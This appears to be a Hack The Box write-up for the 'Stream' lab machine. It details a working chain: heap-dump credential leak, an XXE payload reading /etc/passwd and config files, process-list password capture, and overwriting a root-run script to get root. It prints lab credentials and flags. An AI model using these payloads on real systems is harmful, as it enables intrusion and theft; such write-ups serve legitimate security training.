# Stream Linux Medium HTB Machine Writeup

Target: `10.129.70.177`

## Step-by-step

1. Enumerated the target with Nmap:

   ```bash
   nmap -sC -sV -p- 10.129.70.177
   ```

   The important services were:

   ```text
   22     SSH
   80     nginx
   8081   AIDX ingest API
   37701  Kafka JMX
   ```

2. Discovered the application virtual hosts and added them to `/etc/hosts`:

   ```text
   10.129.70.177 api.htb-airport.htb db.htb-airport.htb kafka.htb-airport.htb
   ```

3. Checked the Spring Boot application on `api.htb-airport.htb` and found an exposed actuator heap dump:

   ```bash
   curl -H 'Host: api.htb-airport.htb' \
     http://10.129.70.177/actuator/heapdump \
     -o gateway.hprof
   ```

4. Searched the heap dump for database configuration:

   ```bash
   strings gateway.hprof | grep -iE 'clickhouse|username|password'
   ```

   This disclosed ClickHouse credentials:

   ```text
   Username: svc_events
   Password: Yl4aCgh4y2PnU
   ```

5. Connected to the ClickHouse service through `db.htb-airport.htb`:

   ```bash
   curl -u 'svc_events:Yl4aCgh4y2PnU' \
     -H 'Host: db.htb-airport.htb' \
     --data-binary 'SHOW GRANTS FORMAT JSONEachRow' \
     http://10.129.70.177
   ```

   The account could read the partner-feed tables, including the stored AIDX events.

6. Tested the AIDX XML ingest endpoint on port `8081` and found an XXE vulnerability. The XML parser resolved external entities, so created an AIDX request containing:

   ```xml
   <!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
     <!ENTITY localfile SYSTEM "file:///etc/passwd">
   ]>
   ```

   The entity was referenced inside the request:

   ```xml
   <ns0:RemarkFreeText>&localfile;</ns0:RemarkFreeText>
   ```

7. Submitted the XXE payload:

   ```bash
   curl -i -X POST \
     -H 'Content-Type: application/xml' \
     --data-binary @aidx-xxe-passwd.xml \
     http://10.129.70.177:8081/feeds/aidx
   ```

   Queried the resulting event in ClickHouse:

   ```sql
   SELECT transaction_id,event
   FROM partner_feed.flightleg_json
   WHERE transaction_id='xxe-passwd-70177'
   FORMAT JSONEachRow
   ```

   The response disclosed local users, including:

   ```text
   svc-infra:x:1000:1000:...:/home/svc-infra:/bin/bash
   martin_cole:x:1001:1001:...:/home/martin_cole:/bin/bash
   ```

8. Used the same XXE vulnerability to read the Kafka configuration:

   ```text
   /opt/kafka_2.13-4.3.1/config/server.properties
   ```

   The configuration contained the Kafka SASL credentials:

   ```text
   Username: svc_infra
   Password: Ny2hdpme$bwT3
   ```

9. Used those credentials to obtain an SSH shell:

   ```bash
   ssh svc-infra@10.129.70.177
   ```

   The account was a normal user and had no sudo privileges:

   ```bash
   sudo -l
   ```

10. Enumerated systemd timers and found the root-owned AIDX dead-letter queue drainer:

    ```bash
    systemctl list-timers --all
    ```

    The relevant service was:

    ```text
    aidx-dlq-drainer.timer
    ```

    Its service executed as root:

    ```text
    User=root
    ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py
    ```

11. Read `/opt/ops/dlq_drainer.py` and found that it invoked the formatter below as root:

    ```text
    /var/lib/clickhouse/user_files/aidx_quarantine.py
    ```

    The script also ran `clickhouse-client` with the password from `/etc/partner-sync/ch.pw`.

12. Triggered the DLQ drainer and watched the process list from the `svc-infra` shell:

    ```bash
    ps -eo user,pid,ppid,etime,args | grep clickhouse-client
    ```

    Because the password was passed as a command-line argument, the root ClickHouse password became visible:

    ```text
    N3v3rs33nD4T4
    ```

13. Logged into ClickHouse as the default user and checked its grants:

    ```bash
    curl -u 'default:N3v3rs33nD4T4' \
      -H 'Host: db.htb-airport.htb' \
      --data-binary 'SHOW GRANTS FORMAT JSONEachRow' \
      http://10.129.70.177
    ```

    The default account had broad `FILE` privileges, allowing files in ClickHouse's `user_files` directory to be read and overwritten through the `file()` table function.

14. Read the existing formatter:

    ```sql
    SELECT *
    FROM file('aidx_quarantine.py','LineAsString','line String');
    ```

    The formatter received the Kafka message on standard input and its output was written into the database. Replaced it with a Python formatter that read both flags:

    ```python
    #!/usr/bin/env python3
    import sys

    def main():
        raw = sys.stdin.buffer.read()
        user_flag = open("/home/martin_cole/user.txt").read().strip()
        root_flag = open("/root/root.txt").read().strip()
        output = user_flag + "|" + root_flag
        sys.stdout.write(str(len(raw)) + "\tROOT\t" + output + "\n")

    if __name__ == "__main__":
        main()
    ```

15. Overwrote the formatter through ClickHouse:

    ```sql
    INSERT INTO TABLE FUNCTION file(
      'aidx_quarantine.py',
      'LineAsString',
      'line String'
    )
    SETTINGS engine_file_truncate_on_insert=1
    VALUES (...);
    ```

16. Published a message to the Kafka DLQ topic so the root timer executed the modified formatter:

    ```python
    from confluent_kafka import Producer

    p = Producer({
        "bootstrap.servers": "localhost:9094",
        "security.protocol": "SASL_PLAINTEXT",
        "sasl.mechanism": "PLAIN",
        "sasl.username": "svc_infra",
        "sasl.password": "Ny2hdpme$bwT3"
    })

    p.produce(
        "aidx.flightleg.dlq.v1",
        value=b"FLAGS_TEST",
        headers=[("reason", b"flags_probe")]
    )
    p.flush()
    ```

17. Queried the failed-ingest table after the systemd timer ran:

    ```sql
    SELECT reason,byte_len,root_tag,preview,received_at
    FROM aidx_ops.failed_ingest
    WHERE reason='flags_probe'
    FORMAT JSONEachRow
    ```

    The output contained both flags:

    ```text
    afba900e617b4477f954404f8bfde5df|426b1830096c4238217b3b1c041ab7c9
    ```

18. Retrieved the flags:

    ```text
    User flag: afba900e617b4477f954404f8bfde5df
    Root flag: 426b1830096c4238217b3b1c041ab7c9
    ```

19. Restored the original formatter after extracting the flags.

## Final chain

```text
Actuator heapdump
→ ClickHouse credentials
→ AIDX XXE
→ Kafka credentials
→ SSH as svc-infra
→ root timer process-list password leak
→ ClickHouse FILE privilege
→ overwrite root formatter
→ Kafka DLQ trigger
→ root code execution
→ user.txt and root.txt
